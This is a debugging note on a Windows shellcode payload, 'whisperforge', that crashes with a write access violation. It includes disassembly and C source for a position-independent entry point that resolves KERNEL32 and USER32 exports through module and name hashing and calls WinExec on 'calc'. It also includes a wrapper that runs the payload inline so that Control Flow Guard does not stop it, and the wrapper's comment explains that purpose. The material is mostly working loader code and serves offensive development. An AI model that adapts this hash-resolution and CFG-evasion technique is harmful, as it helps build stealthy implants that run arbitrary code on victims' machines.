# DEBUG EVIDENCE: payload write-AV at address 1

## Symptom
Payload thread runs inline. VEH catches: code=C0000005 (AV), rw=1 (WRITE),
addr=0x0000000000000001, rip=<payload view base>+0x840 (one hit, process then dies).
ctx0/ctx1 logged correct at wrapper time: ctx0=wf_log_append (7FFC94D51380),
ctx1=g_slot (7FFC94E61980) — both valid DLL addresses.

## wf_stage at blob offset 0x800... NOTE: nm says wf_stage is at 0x840 in this blob.
Disassembly of blob 0x840-0x900 (riptarget = wf_stage entry):
```

whisperforge/tests/build/payload.bin:     file format binary


Disassembly of section .data:

0000000000000840 <.data+0x840>:
 840:	48 85 c9             	test   %rcx,%rcx
 843:	0f 84 ff 00 00 00    	je     0x948
 849:	57                   	push   %rdi
 84a:	56                   	push   %rsi
 84b:	48 89 ce             	mov    %rcx,%rsi
 84e:	53                   	push   %rbx
 84f:	44 89 c3             	mov    %r8d,%ebx
 852:	48 83 ec 40          	sub    $0x40,%rsp
 856:	48 8b 41 08          	mov    0x8(%rcx),%rax
 85a:	48 85 c0             	test   %rax,%rax
 85d:	74 06                	je     0x865
 85f:	89 10                	mov    %edx,(%rax)
 861:	44 89 40 04          	mov    %r8d,0x4(%rax)
 865:	4c 8b 0e             	mov    (%rsi),%r9
 868:	4d 85 c9             	test   %r9,%r9
 86b:	0f 84 c8 00 00 00    	je     0x939
 871:	c7 44 24 20 73 74 3d 	movl   $0x303d7473,0x20(%rsp)
 878:	30 
 879:	89 d1                	mov    %edx,%ecx
 87b:	48 8d 7c 24 20       	lea    0x20(%rsp),%rdi
 880:	48 8d 44 24 34       	lea    0x34(%rsp),%rax
 885:	c6 44 24 24 78       	movb   $0x78,0x24(%rsp)
 88a:	4c 8d 44 24 24       	lea    0x24(%rsp),%r8
 88f:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
 896:	00 00 00 00 
 89a:	66 0f 1f 44 00 00    	nopw   0x0(%rax,%rax,1)
 8a0:	89 ca                	mov    %ecx,%edx
 8a2:	48 83 e8 01          	sub    $0x1,%rax
 8a6:	48 c1 e9 04          	shr    $0x4,%rcx
 8aa:	83 e2 0f             	and    $0xf,%edx
 8ad:	83 c2 30             	add    $0x30,%edx
 8b0:	88 50 01             	mov    %dl,0x1(%rax)
 8b3:	4c 39 c0             	cmp    %r8,%rax
 8b6:	75 e8                	jne    0x8a0
 8b8:	48 89 f9             	mov    %rdi,%rcx
 8bb:	c6 44 24 29 00       	movb   $0x0,0x29(%rsp)
 8c0:	41 ff d1             	call   *%r9
 8c3:	48 8d 0d 3c fa ff ff 	lea    -0x5c4(%rip),%rcx        # 0x306
 8ca:	ff 16                	call   *(%rsi)
 8cc:	41 89 d8             	mov    %ebx,%r8d
 8cf:	48 8d 4c 24 2f       	lea    0x2f(%rsp),%rcx
 8d4:	eb 2d                	jmp    0x903
 8d6:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
 8dd:	00 00 00 00 
 8e1:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
 8e8:	00 00 00 00 
 8ec:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
 8f3:	00 00 00 00 
 8f7:	66 0f 1f 84 00 00 00 	nopw   0x0(%rax,%rax,1)
 8fe:	00 00 

```

## Payload entry disassembly (blob 0x0-0x300) — entry calls 0x840 first (verified rel32 = 0x823 → 0x840)
```

/tmp/payload.bin:     file format binary


Disassembly of section .data:

0000000000000000 <.data>:
   0:	55                   	push   %rbp
   1:	45 31 c0             	xor    %r8d,%r8d
   4:	ba 10 00 00 00       	mov    $0x10,%edx
   9:	31 ed                	xor    %ebp,%ebp
   b:	57                   	push   %rdi
   c:	48 89 cf             	mov    %rcx,%rdi
   f:	56                   	push   %rsi
  10:	53                   	push   %rbx
  11:	48 81 ec 28 01 00 00 	sub    $0x128,%rsp
  18:	e8 e3 07 00 00       	call   0x800
  1d:	48 8d 05 34 0a 00 00 	lea    0xa34(%rip),%rax        # 0xa58
  24:	48 8d 48 0b          	lea    0xb(%rax),%rcx
  28:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
  2f:	00 00 00 00 
  33:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
  3a:	00 00 00 00 
  3e:	66 90                	xchg   %ax,%ax
  40:	0f b6 10             	movzbl (%rax),%edx
  43:	c1 cd 0d             	ror    $0xd,%ebp
  46:	48 83 c0 01          	add    $0x1,%rax
  4a:	01 d5                	add    %edx,%ebp
  4c:	48 39 c8             	cmp    %rcx,%rax
  4f:	75 ef                	jne    0x40
  51:	48 8d 0d 18 0a 00 00 	lea    0xa18(%rip),%rcx        # 0xa70
  58:	48 8d 74 24 21       	lea    0x21(%rsp),%rsi
  5d:	48 89 f2             	mov    %rsi,%rdx
  60:	4c 8d 51 14          	lea    0x14(%rcx),%r10
  64:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
  6b:	00 00 00 00 
  6f:	66 66 2e 0f 1f 84 00 	data16 cs nopw 0x0(%rax,%rax,1)
  76:	00 00 00 00 
  7a:	66 0f 1f 44 00 00    	nopw   0x0(%rax,%rax,1)
  80:	0f b7 01             	movzwl (%rcx),%eax
  83:	44 8d 48 9f          	lea    -0x61(%rax),%r9d
  87:	44 8d 40 e0          	lea    -0x20(%rax),%r8d
  8b:	66 41 83 f9 1a       	cmp    $0x1a,%r9w
  90:	41 0f 42 c0          	cmovb  %r8d,%eax
  94:	48 83 c1 02          	add    $0x2,%rcx
  98:	48 83 c2 02          	add    $0x2,%rdx
  9c:	88 42 fd             	mov    %al,-0x3(%rdx)
  9f:	88 62 fe             	mov    %ah,-0x2(%rdx)
  a2:	4c 39 d1             	cmp    %r10,%rcx
  a5:	75 d9                	jne    0x80
  a7:	48 8d 5c 24 20       	lea    0x20(%rsp),%rbx
  ac:	31 c9                	xor    %ecx,%ecx
  ae:	4c 8d 44 24 34       	lea    0x34(%rsp),%r8
  b3:	48 89 d8             	mov    %rbx,%rax
  b6:	66 2e 0f 1f 84 00 00 	cs nopw 0x0(%rax,%rax,1)
  bd:	00 00 00 
  c0:	0f b6 10             	movzbl (%rax),%edx
  c3:	c1 c9 0d             	ror    $0
```

## wf_stage C source
```c
static void wf_stage(WF_CTX* ctx, unsigned n, unsigned v) {
    char m[32];
    if (ctx == 0) return;
    if (ctx->slot) { ctx->slot[0] = n; ctx->slot[1] = v; }
    if (ctx->logf) {
        m[0] = 's'; m[1] = 't'; m[2] = '='; m[3] = '0'; m[4] = 'x';
        wf_zhex(m + 5, (unsigned long long)n);
        m[9] = 0;
        ctx->logf(m);
        ctx->logf(" val=0x");
        wf_zhex(m, (unsigned long long)v);
        m[8] = 0;
        ctx->logf(m);
        ctx->logf(";\r\n");
    }
}

unsigned long long wf_entry_point(WF_CTX* ctx) {
    wf_stage(ctx, 0x10, 0);
    /* in .text: the loader extracts .text raw — .rdata refs would dangle */
    static const unsigned char kname[] __attribute__((section(".text$wf_zdata"))) = {
        'K',0,'E',0,'R',0,'N',0,'E',0,'L',0,'3',0,'2',0,
        '.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char fname[] __attribute__((section(".text$wf_zdata"))) = { 'W','i','n','E','x','e','c',0 };
    static const char cmd[] __attribute__((section(".text$wf_zdata"))) = { 'c','a','l','c',0 };
    static const unsigned char uname[] __attribute__((section(".text$wf_zdata"))) = {
        'U',0,'S',0,'E',0,'R',0,'3',0,'2',0,'.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char mbname[] __attribute__((section(".text$wf_zdata"))) = { 'M','e','s','s','a','g','e','B','o','x','A',0 };
    static const char s_k32[] __attribute__((section(".text$wf_zdata"))) = "k32=";
    static const char s_fn[]  __attribute__((section(".text$wf_zdata"))) = "fn=";
    static const char s_go[]  __attribute__((section(".text$wf_zdata"))) = "calling fn";
    unsigned long long k32, fn;
    msgbox_t mb;
    typedef unsigned long long (*winexec_t)(const char*, unsigned);
    mb = (msgbox_t)wf_find_func_deep(wf_find_module(wf_hash_upper_utf16((const unsigned short*)uname, 10)),
                                     wf_hash(mbname, 11), 0);
    wf_stage(ctx, 0x20, (unsigned)mb);
    k32 = wf_find_module(wf_hash_upper_utf16((const unsigned short*)kname, 12));
    if (!k32) { wf_stage(ctx, 0x22, 0); return 1; }
    wf_stage(ctx, 0x22, (unsigned)k32);
    wf_zbox(mb, s_k32, k32);
    fn = wf_find_func_deep(k32, wf_hash(fname, 7), 0);
    if (!fn) { wf_stage(ctx, 0x23, 0); return 2; }
    wf_stage(ctx, 0x23, (unsigned)fn);
    wf_zbox(mb, s_fn, fn);
    if (mb) mb(0, s_go, "wf-pl", 0);
    wf_stage(ctx, 0x30, 0);
    ((winexec_t)fn)(cmd, 5);
    wf_stage(ctx, 0x31, 3);
    return 3;
}

```

## wf_entry_point C source
```c
unsigned long long wf_entry_point(WF_CTX* ctx) {
    wf_stage(ctx, 0x10, 0);
    /* in .text: the loader extracts .text raw — .rdata refs would dangle */
    static const unsigned char kname[] __attribute__((section(".text$wf_zdata"))) = {
        'K',0,'E',0,'R',0,'N',0,'E',0,'L',0,'3',0,'2',0,
        '.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char fname[] __attribute__((section(".text$wf_zdata"))) = { 'W','i','n','E','x','e','c',0 };
    static const char cmd[] __attribute__((section(".text$wf_zdata"))) = { 'c','a','l','c',0 };
    static const unsigned char uname[] __attribute__((section(".text$wf_zdata"))) = {
        'U',0,'S',0,'E',0,'R',0,'3',0,'2',0,'.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char mbname[] __attribute__((section(".text$wf_zdata"))) = { 'M','e','s','s','a','g','e','B','o','x','A',0 };
    static const char s_k32[] __attribute__((section(".text$wf_zdata"))) = "k32=";
    static const char s_fn[]  __attribute__((section(".text$wf_zdata"))) = "fn=";
    static const char s_go[]  __attribute__((section(".text$wf_zdata"))) = "calling fn";
    unsigned long long k32, fn;
    msgbox_t mb;
    typedef unsigned long long (*winexec_t)(const char*, unsigned);
    mb = (msgbox_t)wf_find_func_deep(wf_find_module(wf_hash_upper_utf16((const unsigned short*)uname, 10)),
                                     wf_hash(mbname, 11), 0);
    wf_stage(ctx, 0x20, (unsigned)mb);
    k32 = wf_find_module(wf_hash_upper_utf16((const unsigned short*)kname, 12));
    if (!k32) { wf_stage(ctx, 0x22, 0); return 1; }
    wf_stage(ctx, 0x22, (unsigned)k32);
    wf_zbox(mb, s_k32, k32);
    fn = wf_find_func_deep(k32, wf_hash(fname, 7), 0);
    if (!fn) { wf_stage(ctx, 0x23, 0); return 2; }
    wf_stage(ctx, 0x23, (unsigned)fn);
    wf_zbox(mb, s_fn, fn);
    if (mb) mb(0, s_go, "wf-pl", 0);
    wf_stage(ctx, 0x30, 0);
    ((winexec_t)fn)(cmd, 5);
    wf_stage(ctx, 0x31, 3);
    return 3;
}

```

## wrapper wf_dbg_start C source
```c
static DWORD WINAPI wf_dbg_start(LPVOID p) {
    unsigned char* q = (unsigned char*)p;
    char m[64];
    unsigned i;
    DWORD xc = 0;
    HANDLE ht;
    /* ctx passed to the payload: {logf, slot} — payload file-logs each stage */
    void* ctx[2];
    extern void wf_log_append(const char*);
    ctx[0] = (void*)wf_log_append;
    ctx[1] = (void*)g_slot;
    extern char wf_g_log[];
    (void)wf_g_log;
    {
        DWORD lo0 = (DWORD)(unsigned long long)ctx[0], hi0 = (DWORD)((unsigned long long)ctx[0] >> 32);
        DWORD lo1 = (DWORD)(unsigned long long)ctx[1], hi1 = (DWORD)((unsigned long long)ctx[1] >> 32);
        wsprintfA(m, "ctx0=%08X%08X ctx1=%08X%08X;", hi0, lo0, hi1, lo1);
        wf_log_append(m);
    }
    wf_log_append("thr enter bytes=");
    for (i = 0; i < 8; i++) {
        unsigned b = q[i];
        char h[3];
        h[0] = (b >> 4) < 10 ? '0' + (b >> 4) : 'A' + (b >> 4) - 10;
        h[1] = (b & 15) < 10 ? '0' + (b & 15) : 'A' + (b & 15) - 10;
        h[2] = 0;
        wf_log_append(h);
    }
    wf_log_append(";");
    /* run the payload INLINE on this (non-CFG-instrumented) thread:
       a separate CreateThread into anonymous memory gets its start address
       CFG-validated by Windows and fast-fails before any payload code runs */
    wf_log_append("pl call;");
    xc = (DWORD)((unsigned long long (*)(void*))p)((void*)ctx);
    wsprintfA(m, "thr done exit=%08lX;", (unsigned long)xc);
    wf_log_append(m);
    return 0;
}

```

## wrapper wf_dbg_start disassembly (real binary)
```
not found
```

## Question
Why does the payload's first wf_stage call fault writing to address 0x1?
